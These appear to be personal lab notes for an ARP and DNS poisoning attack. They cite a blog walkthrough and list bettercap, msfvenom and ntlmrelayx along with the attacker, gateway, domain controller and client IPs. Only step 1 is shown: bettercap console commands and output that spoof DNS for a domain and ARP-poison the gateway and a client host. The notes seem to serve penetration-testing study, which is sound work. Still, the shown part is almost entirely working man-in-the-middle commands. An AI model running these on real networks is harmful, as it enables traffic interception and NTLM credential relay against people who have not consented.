MANUAL:https://ivanitlearning.wordpress.com/2019/04/07/arp-dns-poisoning-with-bettercap-and-impacket-ntlmrelayx/

Tools:
* bettercap
* msfvenom
* ntlmrelayx

IPs
Attacker 172.16.5.150
Gateway 172.16.5.1
Domain Controller 172.16.5.10
Some client host 172.16.5.30

1. set up bettercap for ARP/DNS spoofing
```bash
172.16.5.0/24 > 172.16.5.150  » set dns.spoof.address 172.16.5.150
172.16.5.0/24 > 172.16.5.150  » set dns.spoof.domains sportsfoo.com
172.16.5.0/24 > 172.16.5.150  » get dns.spoof*


                           dns.spoof.address: '172.16.5.150'
                               dns.spoof.all: 'false'
                           dns.spoof.domains: 'sportsfoo.com'
                             dns.spoof.hosts: ''

172.16.5.0/24 > 172.16.5.150  » set arp.spoof.targets 172.16.5.1, 172.16.5.30
172.16.5.0/24 > 172.16.5.150  » set arp.spoof.internal true
172.16.5.0/24 > 172.16.5.150  » get arp*


                          arp.spoof.internal: 'true'
                           arp.spoof.targets: '172.16.5.1, 172.16.5.30'
                         arp.spoof.whitelist: ''
```